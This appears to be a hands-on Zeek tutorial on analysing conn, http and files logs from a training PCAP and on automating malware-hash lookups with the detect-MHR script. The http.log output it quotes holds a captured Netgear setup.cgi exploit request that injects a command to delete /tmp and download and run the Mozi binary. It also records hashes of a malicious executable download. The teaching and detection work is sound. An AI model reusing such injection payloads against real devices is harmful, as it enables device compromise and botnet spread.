# Using scripts

The goal of this tutorial is to practice analyzing Zeek logs and understand how scripts can be used effectively to extend Zeek's analysis capabilities.

Traffic data consists of a small PCAP, provided as zeek-training material from the official [repository](https://github.com/zeek/zeek-training/blob/IR-with-Zeek/Incident-Response-With-Zeek/exercises/01-exercise-logs/Traces/01-conn.log.pcap). The PCAP is already provided in /pcaps/2_conn.log.pcap


## Setup 

Start the containers and open a shell in the zeek container.

```bash
$ docker compose up -d
$ docker compose exec zeek bash
```

Create a dedicated output directory (use a new empty directory if repeating the analysis):

```bash
$ mkdir -p /out/2_scripts
$ cd /out/2_scripts
```

Generate the logs

```bash
$  zeek -C -r /pcaps/2_conn.log.pcap 
```

## Overview of the  traffic

Start from `conn.log`


```bash
$ zeek-cut < conn.log | wc -l
```

There are 69 connection records

```bash
$ zeek-cut -m id.orig_h id.orig_p id.resp_h id.resp_p proto <  conn.log
```

Some observations
- Both IPv4 and IPv6 traffic is present.
- 26.230.81.204 contacts 140.110.202.243 on multiple TCP destination ports, suggesting a possible port scan.
- Different private network ranges are observed, suggesting that the PCAP contains traffic from different network environments.



```bash
zeek-cut -m -d ts < conn.log | sort | head -1
```

```bash
zeek-cut -d ts < conn.log | sort | tail -1
```

The first connection starts at 2004-12-05T19:16:24+0000, whereas the last one starts at 2025-02-21T21:15:48+0000. This suggests that the pcap file was purposely created by combining different traffic captures for training purposes.

Proceed with the analysis of `conn.log`, and try to answer the following questions:

- Which connection has the longest duration?
- Which IP sent the most data?
- Other than TCP, UDP, ICMP what transport-layer protocols are in use?
- Count the occurrences of all the application-layer protocols identified by zeek.
- Select and show all UDP flows.

## http.log

You may have discovered that some connections have http in the service field. Thus, check the http logs.

```bash
zeek-cut -m < http.log 
```

```text
ts	uid	id.orig_h	id.orig_p	id.resp_h	id.resp_p	trans_depth	method	host	uri	referrer	version	user_agent	origin	request_body_len	response_body_len	status_code	status_msg	info_code	info_msg	tags	username	password	proxied	orig_fuids	orig_filenames	orig_mime_types	resp_fuids	resp_filenames	resp_mime_types
1210953057.917183	CuPgLU3G0SEYhAiTM8	192.168.2.16	1578	75.126.203.78	80	1	POST	download913.avast.com	/cgi-bin/iavs4stats.cgi	-	1.1	Syncer/4.80 (av_pro-1169;f)	-	589	0	204	<empty>	-	(empty)	-	-	-	FS64me2T5SbKZ5Cp53	-	text/plain	-	-	-
1210953061.585996	CSvGMg45TFbEmUoTe5	2001:0:4137:9e50:8000:f12a:b9c8:2815	1286	2001:4860:0:2001::68	80	1	GET	ipv6.google.com	/	-	1.1	Mozilla/5.0 (Windows; U; Windows NT 5.1; en-US; rv:1.9b5) Gecko/2008032620 Firefox/3.0b5	-	0	6640	200	OK	-	-	(empty)	-	-	-	-	-	-	F6Q5fr1axmaI8Oxy77	-	text/html
1210953073.381474	CSvGMg45TFbEmUoTe5	2001:0:4137:9e50:8000:f12a:b9c8:2815	1286	2001:4860:0:2001::68	80	2	GET	ipv6.google.com	/search?hl=en&q=Wireshark+!&btnG=Google+Search	http://ipv6.google.com/	1.1	Mozilla/5.0 (Windows; U; Windows NT 5.1; en-US; rv:1.9b5) Gecko/2008032620 Firefox/3.0b5	-	0	25119	200	OK	-	-	(empty)	-	-	-	-	-	-	FGaesFZVSRZcEseFi	-	text/html
1210953074.674817	CnB5NJ18VZGCUyqXth	192.168.2.16	1580	67.228.110.120	80	1	GET	www.wireshark.org	/	http://ipv6.google.com/search?hl=en&q=Wireshark+%21&btnG=Google+Search	1.1	Mozilla/5.0 (Windows; U; Windows NT 5.1; en-US; rv:1.9b5) Gecko/2008032620 Firefox/3.0b5	-	0	11845	200	OK	-	-	(empty)	-	-	-	-	-	-	FxVarSo2RcFkvGFxd	-	text/html
1601460075.632871	CoP3Td2AM96xjWV38e	206.210.229.35	48684	128.11.134.107	8080	1	GET	-	/setup.cgi?next_file=netgear.cfg&todo=syscmd&cmd=rm+-rf+/tmp/*;wget+http://202.83.38.162:40090/Mozi.m+-O+/tmp/netgear;sh+netgear&curpath=/&currentsetting.htm=1	-	1.0	-	-	0	178	404	Not Found	-	-	(empty)	-	-	-	-	-	-	Fnkgbp3FCKSEpon878	-	text/html
1631629821.227579	CiGWWl3d3YEOek0fJ1	10.0.0.147	49712	172.245.26.145	80	1	GET	172.245.26.145	/av/	-	1.1	Mozilla/5.0 (Windows NT 10.0; WOW64; Trident/7.0; rv:11.0) like Gecko	-	0	301	404	Not Found	-	-	(empty)	-	-	-	-	-	-	FoOfwAc28wuOAc4Rf	-	text/html
1631629826.524745	CiGWWl3d3YEOek0fJ1	10.0.0.147	49712	172.245.26.145	80	2	GET	172.245.26.145	/aje/	-	1.1	Mozilla/5.0 (Windows NT 10.0; WOW64; Trident/7.0; rv:11.0) like Gecko	-	0	979	200	OK	-	-	(empty)	-	-	-	-	-	-	Fi2XDW29PwRIWFuqK7	-	text/html
1631629828.605399	CiGWWl3d3YEOek0fJ1	10.0.0.147	49712	172.245.26.145	80	3	GET	172.245.26.145	/aje/aje.exe	http://172.245.26.145/aje/	1.1	Mozilla/5.0 (Windows NT 10.0; WOW64; Trident/7.0; rv:11.0) like Gecko	582144	200	OK	-	-	(empty)	-	-	-	-	-	-	FUM7MD49Q5Hy8WVyUc	-	application/x-dosexec
1740172548.601336	CxpEN946Py0s1NXeA3	10.0.2.15	37220	192.168.86.36	8000	1	GET	192.168.86.36:8000	/file.png	http://192.168.86.36:8000/	1.0	Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0	-	0	723736	200	OK	-	-	(empty)	-	-	-	-	-	-	FX1jvqROSfPK18N	-	application/pdf
```



Analyze in detail the `http.log` file with refined commands and try to answer the following questions:

- Which antivirus software is observed in the network traffic?
- What did the user search for on Google?
- Is there any evidence of an exploitation attempt? What was its likely objective? 
- Were any executable files downloaded? Are there any suspicious downloads?
- Are there any inconsistencies between file extensions and actual MIME types?- Are any HTTP servers running on non-standard ports?


The diversity of traffic data represented in the PCAP file enables additional analyses: enjoy exploring other logs (e.g., smtp.log, ssh.log, mysql.log). In the following we will focus on files.log.

## Files logs

The discrepancy between file extensions and actual MIME type suggests that the files observed in http transactions deserve further investigation


```bash
zeek-cut -m < files.log 
```

```text
ts	fuid	uid	id.orig_h	id.orig_p	id.resp_h	id.resp_p	source	depth	analyzers	mime_type	filename	duration	local_orig	is_orig	seen_bytes	total_bytes	missing_bytes	overflow_bytestimedout	parent_fuid	md5	sha1	sha256	extracted	extracted_cutoff	extracted_size
1210953057.917318	FS64me2T5SbKZ5Cp53	CuPgLU3G0SEYhAiTM8	192.168.2.16	1578	75.126.203.78	80	HTTP	0	(empty)	text/plain	-	0.000000	T	T	589	589	0	0	F	-	-	-
1210953061.874764	F6Q5fr1axmaI8Oxy77	CSvGMg45TFbEmUoTe5	2001:0:4137:9e50:8000:f12a:b9c8:2815	1286	2001:4860:0:2001::68	80	HTTP	0	(empty)	text/html	-	0.002011	F	F	6640	-	0	-
1210953073.689330	FGaesFZVSRZcEseFi	CSvGMg45TFbEmUoTe5	2001:0:4137:9e50:8000:f12a:b9c8:2815	1286	2001:4860:0:2001::68	80	HTTP	0	(empty)	text/html	-	0.425418	F	F	25119	-	0	-
1210953074.788854	FxVarSo2RcFkvGFxd	CnB5NJ18VZGCUyqXth	192.168.2.16	1580	67.228.110.120	80	HTTP	0	(empty)	text/html	-	0.106482	F	F	11845	-	0	0	F	-	-	-
1601334042.300697	FwQCzwK0oAW1DOr2e	CTlobr2JGlZ6ZwdPI1	10.20.0.1	13910	10.10.0.1	25	SMTP	1	(empty)	text/plain	-	0.000000	T	T	301	-	0	0	F	-	-	-
1601460076.108903	Fnkgbp3FCKSEpon878	CoP3Td2AM96xjWV38e	206.210.229.35	48684	128.11.134.107	8080	HTTP	0	(empty)	text/html	-	0.000000	F	F	178	178	0	0	F	-	-	-
1631629821.318863	FoOfwAc28wuOAc4Rf	CiGWWl3d3YEOek0fJ1	10.0.0.147	49712	172.245.26.145	80	HTTP	0	(empty)	text/html	-	0.000000	F	F	301	301	0	0	F	-	-	-
1631629826.629872	Fi2XDW29PwRIWFuqK7	CiGWWl3d3YEOek0fJ1	10.0.0.147	49712	172.245.26.145	80	HTTP	0	(empty)	text/html	-	0.000000	F	F	979	979	0	0	F	-	-	-
1631629828.696942	FUM7MD49Q5Hy8WVyUc	CiGWWl3d3YEOek0fJ1	10.0.0.147	49712	172.245.26.145	80	HTTP	0	PE	application/x-dosexec	-	0.579973	F	F	582144	582144	0	0	F	-	-
1740172548.602452	FX1jvqROSfPK18N	CxpEN946Py0s1NXeA3	10.0.2.15	37220	192.168.86.36	8000	HTTP	0	(empty)	application/pdf	-	0.007525	T	F	723736	723736	0	0	F	-	-	-	-
```

Analyze in detail the `files.log` file with refined commands and try to answer the following questions:

- How many files are identified by zeek? 
- Are all of them transferred over HTTP?
- How many files are observed for each MIME type?

It would be valuable for the analyst to have file hashes, so to lookup their presence as IoCs on threat intelligence platforms.

Interestingly, Zeek installation comes with an optional script (not loaded by default), frameworks/files/hash-all-files, which enables MD5, SHA1 and SHA256 computation for observed files.

Let's repeat the analysis by loading this script.
```bash
zeek -C -r /pcaps/2_conn.log.pcap frameworks/files/hash-all-files
```

Let's check the record related to the executable file:

```bash
zeek-cut -m  < files.log | grep -E "exec|^ts"
```

```text
ts	fuid	uid	id.orig_h	id.orig_p	id.resp_h	id.resp_p	source	depth	analyzers	mime_type	filename	duration	local_orig	is_orig	seen_bytes	total_bytes	missing_bytes	overflow_bytestimedout	parent_fuid	md5	sha1	sha256	extracted	extracted_cutoff	extracted_size
1631629828.696942	FUM7MD49Q5Hy8WVyUc	C6n5qG4Whh1hCw2Ft6	10.0.0.147	49712	172.245.26.145	80	HTTP	0	SHA256,PE,SHA1,MD5	application/x-dosexec	-	0.579973	F	F	582144	582144	0	0	013a4e7ceeca48e4789b1bdf4e0dfed2	37e0a1413e9eeb107c209de8fbb7013fd915c159	a8e94f53ada121b11e44479e5a2fe850d7be14d3756d3211e990971f2440ae86	-	-	-

```

Now, we can look up the md5 hash on a threat intelligence platform (e.g., VirusTotal).

![vt](images/2_vt.png)

Notably, 58 out of 71 security vendors flag the file as malicious.
In a real investigation, it would be worth deepening the analysis, pivoting on the file identifier (FUID) and searching for further evidence. 

### Automating malware hash lookups

So far, we have manually checked the reputation of a downloaded file using its hash. It would be valuable for the analyst to automate this process and receive notifications whenever potentially malicious files are identified.

Zeek provides another optional script, `frameworks/files/detect-MHR`, which automatically checks file hashes against Team Cymru's Malware Hash Registry (MHR). The script is reported in the following.


```text
##! Detect file downloads that have hash values matching files in Team
##! Cymru's Malware Hash Registry (https://www.team-cymru.com/mhr).

@load base/frameworks/files
@load base/frameworks/notice
@load frameworks/files/hash-all-files

module TeamCymruMalwareHashRegistry;

export {
	redef enum Notice::Type += {
		## The hash value of a file transferred over HTTP matched in the
		## malware hash registry.
		Match
	};

	## File types to attempt matching against the Malware Hash Registry.
	option match_file_types = /application\/x-dosexec/ |
	                         /application\/vnd\.ms-cab-compressed/ |
	                         /application\/pdf/ |
	                         /application\/x-shockwave-flash/ |
	                         /application\/x-java-applet/ |
	                         /application\/jar/ |
	                         /video\/mp4/;

	## The Match notice has a sub message with a URL where you can get more
	## information about the file. The %s will be replaced with the SHA-1
	## hash of the file.
	option match_sub_url = "https://www.virustotal.com/gui/search/%s";

	## The malware hash registry runs each malware sample through several
	## A/V engines.  Team Cymru returns a percentage to indicate how
	## many A/V engines flagged the sample as malicious. This threshold
	## allows you to require a minimum detection rate.
	option notice_threshold = 10;
}

function do_mhr_lookup(hash: string, fi: Notice::FileInfo)
	{
	local hash_domain = fmt("%s.malware.hash.cymru.com", hash);

	when [hash, fi, hash_domain] ( local MHR_result = lookup_hostname_txt(hash_domain) )
		{
		# Data is returned as "<dateFirstDetected> <detectionRate>"
		local MHR_answer = split_string1(MHR_result, / /);

		if ( |MHR_answer| == 2 )
			{
			local mhr_detect_rate = MHR_answer[1] as count;

			if ( mhr_detect_rate >= notice_threshold )
				{
				local mhr_first_detected = (MHR_answer[0] as double) as time;
				local readable_first_detected = strftime("%Y-%m-%d %H:%M:%S", mhr_first_detected);
				local message = fmt("Malware Hash Registry Detection rate: %d%%  Last seen: %s", mhr_detect_rate, readable_first_detected);
				local virustotal_url = fmt(match_sub_url, hash);
				# We don't have the full fa_file record here in order to
				# avoid the "when" statement cloning it (expensive!).
				local n: Notice::Info = Notice::Info($note=Match, $msg=message, $sub=virustotal_url);
				Notice::populate_file_info2(fi, n);
				NOTICE(n);
				}
			}
		}
	}

event file_hash(f: fa_file, kind: string, hash: string)
	{
	if ( kind == "sha1" && f?$info && f$info?$mime_type &&
	     match_file_types in f$info$mime_type )
		do_mhr_lookup(hash, Notice::create_file_info(f));
	}
```

Let's get a general understanding of the logic implemented by the script (check the [docs](https://docs.zeek.org/en/lts/tutorial/scripting/basics.html#understanding-a-real-script))

- Whenever a file hash is computed, the file_hash event is generated.
- The corresponding event handler checks whether the hash is a SHA1 hash and whether the file MIME type matches one of the configured types of interest.
- If these conditions are satisfied, the do_mhr_lookup() function is invoked. This function queries Team Cymru's Malware Hash Registry.
- If a valid response is received and the reported detection rate is greater than or equal to the configured threshold (10% by default), the function generates a notice by invoking NOTICE().
- By default, the notice is recorded in notice.log and includes information about the file, the lookup result and a link to VirusTotal for further investigation.

Let's repeat the analysis by loading this script.
```bash
zeek -C -r /pcaps/2_conn.log.pcap frameworks/files/detect-MHR
```

Let's check the record related to the executable file:

```bash
zeek-cut -m  < notice.log 
```

```text
ts	uid	id.orig_h	id.orig_p	id.resp_h	id.resp_p	fuid	file_mime_type	file_desc	proto	notemsg	sub	src	dst	p	n	peer_descr	actions	email_dest	suppress_for	remote_location.country_coderemote_location.region	remote_location.city	remote_location.latitude	remote_location.longitude
1740168216.410346	CqUV4f9d9tLL406L6	10.0.0.147	49712	172.245.26.145	80	FUM7MD49Q5Hy8WVyUc	application/x-dosexec	http://172.245.26.145/aje/aje.exe	tcp	TeamCymruMalwareHashRegistry::Match	Malware Hash Registry Detection rate: 31%  Last seen: 2024-09-18 20:54:44	https://www.virustotal.com/gui/search/37e0a1413e9eeb107c209de8fbb7013fd915c159	10.0.0.147	172.245.26.145	80	-	-	Notice::ACTION_LOG	(empty)	3600.000000	-	-	-	-	-
```

In a nutshell, this example shows that scripts can implement custom analysis logic in response to events, can interact with external services and can generate security notifications.


In practice, Zeek can be run with an extended set of capabilities by loading the `local.zeek` script.

Among the optional scripts loaded by `local.zeek` in our installation is `policy/frameworks/files/detect-MHR.zeek`, which enables such automatic malware hash lookups.





